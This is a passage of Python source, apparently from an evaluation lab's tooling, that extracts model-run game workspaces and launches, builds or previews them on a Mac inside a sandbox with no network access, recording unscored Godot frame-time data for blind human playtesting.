            if ("Project FPS:" in line or line.startswith("Godot Engine v") or "Using Device" in line
                    or "V-Sync mode: Enabled" in line):
                kept.append(line)
    return "\n".join(kept)


def record_mac_playtest(run_id, proc, started):
    """Drain the stdout of a Godot game launched for a person until it closes, then append its frame-time summary to
    the run folder's perf-mac.json: a recorded, unscored measurement on this Mac's real GPU (the sandbox on the boxes
    renders in software, so frame times there say nothing about performance)."""
    try:
        text = _perf_lines(proc.stdout)
    finally:
        proc.stdout.close()
        proc.wait()
    try:
        perf = parse_godot_perf(text)
        if not perf:
            return
        out = runs_view.find_run(run_id) / "perf-mac.json"
        data = runs_view.read_json(out) or {"note": "Unscored. Godot --print-fps (once a second) while the game ran on "
                                                    "this Mac's GPU; V-Sync caps the rate at the display refresh.",
                                            "sessions": []}
        data["sessions"] = (data.get("sessions") or [])[-49:]   # keep the file small: the last 50 sessions
        data["sessions"].append({"at": time.strftime("%Y-%m-%dT%H:%M:%S%z", time.localtime(started)),
                                 "host": "this Mac (lab autoplay)", "wall_s": round(time.time() - started, 1), **perf})
        tmp = out.with_name(out.name + ".tmp")
        tmp.write_text(json.dumps(data, indent=1) + "\n")
        os.replace(tmp, out)
    except (OSError, ValueError):
        pass


def launch_on_mbp(run_id, mode="auto", dest=None):
    """Extract a run's workspace.tar.gz and launch/build/preview it locally on this MacBook Pro. `dest` overrides the
    play folder (blind judging extracts under the entry code so no path names the model)."""
    if not runs_view.RUN_ID.fullmatch(str(run_id or "")):
        raise ValueError("Invalid run id.")
    if mode not in ("auto", "godot", "godot-editor", "web", "build", "finder"):
        raise ValueError("Unsupported launch mode.")

    play_dir = extract_workspace(run_id, dest=dest)
    godot_dir = _find_subdir_with(play_dir, "project.godot")
    html_dir = (play_dir / "dist") if (play_dir / "dist" / "index.html").is_file() else _find_subdir_with(play_dir, "index.html")
    has_cmake = (play_dir / "CMakeLists.txt").is_file()
    has_make = (play_dir / "Makefile").is_file()
    has_pkg = (play_dir / "package.json").is_file()

    if mode == "auto":
        if godot_dir:
            mode = "godot"
        elif html_dir:
            mode = "web"
        elif has_cmake or has_make or has_pkg:
            mode = "build"
        else:
            mode = "finder"

    if mode in ("godot", "godot-editor"):
        if not godot_dir:
            raise ValueError("No project.godot found in this workspace.")
        godot_bin = find_godot_binary()
        if not godot_bin:
            raise ValueError("Godot is not installed in /Applications on this Mac.")
        argv = [godot_bin, "--path", str(godot_dir)] + (["-e"] if mode == "godot-editor" else ["--print-fps"])
        if mode == "godot":   # record frame times on this Mac's GPU (unscored), summarised when the game closes
            proc = subprocess.Popen(sandboxed(argv, play_dir), env=minimal_env(), stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, start_new_session=True)
            threading.Thread(target=record_mac_playtest, args=(run_id, proc, time.time()), daemon=True).start()
        else:
            subprocess.Popen(sandboxed(argv, play_dir), env=minimal_env(), stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL, start_new_session=True)
        return {
            "ok": True,
            "mode": mode,
            "message": f"Launched {'Godot Editor' if mode == 'godot-editor' else 'Godot game'} on this MacBook Pro "
                       "(sandboxed: no network, no other programs, writes only to its folder).",
            "play_dir": str(godot_dir),
            "command": " ".join(argv),
        }

    if mode == "web":
        target_dir = html_dir or play_dir
        port = _start_web_preview(run_id, target_dir, anchor=play_dir)
        url = f"http://127.0.0.1:{port}/"
        return {
            "ok": True,
            "mode": "web",
            "url": url,
            "message": f"Isolated localhost preview running at {url} (separate origin from lab).",
            "play_dir": str(target_dir),
        }

    if mode == "build":
        play_dir = play_dir.resolve()
        env = build_env()
        # Linux scripts fall back to /tmp/xdg-runtime-$UID, which the sandbox does not let them create.
        runtime = safe_dir(play_dir / ".lab-runtime")
        env["XDG_RUNTIME_DIR"] = str(runtime)
        # Saves, settings and caches (~/.local/state and friends) are outside what the sandbox lets it write.
        for var, sub in (("XDG_STATE_HOME", "state"), ("XDG_DATA_HOME", "data"), ("XDG_CONFIG_HOME", "config"),
                         ("XDG_CACHE_HOME", "cache")):
            env[var] = str(safe_dir(runtime / sub))
        fonts = {k: v for k, v in font_env(play_dir).items() if k not in os.environ}
        env.update(fonts)
        logs = []
        removed = drop_foreign_cmake_caches(play_dir)
        if removed:
            logs.append("Removed build folders made on the run box (CMake cannot reuse them here): " + ", ".join(removed))
        run_sh = play_dir / "bench" / "run.sh"
        if fonts:
            logs.append("Font for this Mac: " + ", ".join(f"{k}={v}" for k, v in fonts.items()))
        url = None
        launched = False
        play_failed = False
        try:
            if run_sh.is_file() and not run_sh.is_symlink():
                # The output contract: `bench/run.sh build` builds from a clean checkout, `bench/run.sh play` launches it.
                built_ok, out = _run_sandboxed(["/bin/bash", "bench/run.sh", "build"], play_dir, env)
                logs.append(out)
                if built_ok:
                    play_log, log_handle = open_host_log(play_dir.name + "-play")
                    with log_handle as log_file:
                        proc = subprocess.Popen(sandboxed(["/bin/bash", "bench/run.sh", "play"], play_dir,
                                                          TOOLCHAIN_DIRS + (str(play_dir),)),
                                                cwd=play_dir, env=env, stdout=log_file, stderr=subprocess.STDOUT,
                                                start_new_session=True)
                    try:
                        code = proc.wait(timeout=PLAY_SETTLE_S)
                    except subprocess.TimeoutExpired:
                        launched = True   # still running: the window is up
                    else:
                        tail = play_log.read_text(errors="replace")[-1500:].strip()   # the lab's own file
                        logs.append(f"bench/run.sh play exited with {code} within {PLAY_SETTLE_S} s:\n{tail}")
                        play_failed = True
            elif has_cmake:
                built_ok, out = _run_sandboxed(
                    ["/bin/bash", "-c", "cmake -S . -B build-mac && cmake --build build-mac -j4"], play_dir, env)
                logs.append(out)
            elif has_make:
                built_ok, out = _run_sandboxed(["/usr/bin/make", "-j4"], play_dir, env)
                logs.append(out)
            elif has_pkg:
                # No network in the sandbox: a project that needs packages fails here, which the contract forbids anyway.
                built_ok, out = _run_sandboxed(["/bin/bash", "-c", "npm run build"], play_dir, env)
                logs.append(out)
                if built_ok:
                    out_dir = (play_dir / "dist") if (play_dir / "dist" / "index.html").is_file() else _find_subdir_with(play_dir, "index.html")
                    if out_dir:
                        port = _start_web_preview(run_id, out_dir, anchor=play_dir)
                        url = f"http://127.0.0.1:{port}/"
            else:
                raise ValueError("No bench/run.sh, CMakeLists.txt, Makefile, or package.json found to build.")
        except subprocess.TimeoutExpired:
            built_ok = False
            logs.append(f"Build timed out after {BUILD_TIMEOUT_S} s.")

        if built_ok and not url and not launched and shutil.which("open"):
            subprocess.Popen(["open", str(play_dir)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
        if not built_ok:
            message = "Build failed on this Mac (sandboxed): the log is below the row."
        elif play_failed:
            message = "Built on this Mac, but bench/run.sh play quit straight away: its output is below the row."
        elif launched:
            message = "Built on this Mac and launched with bench/run.sh play (sandboxed: no network, writes only to its folder)."
        else:
            message = "Built on this Mac" + (f": preview at {url}" if url else "; opened the folder in Finder.")
        return {
            "ok": built_ok and not play_failed,
            "mode": "build",
            "url": url,
            "launched": launched,
            "play_dir": str(play_dir),
            "log": "\n".join(logs)[-6000:],
            "message": message,
        }

    # mode == "finder"
    if shutil.which("open"):
        subprocess.Popen(["open", str(play_dir)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    return {
        "ok": True,
        "mode": "finder",
        "message": f"Extracted workspace and opened in Finder.",
        "play_dir": str(play_dir),
    }
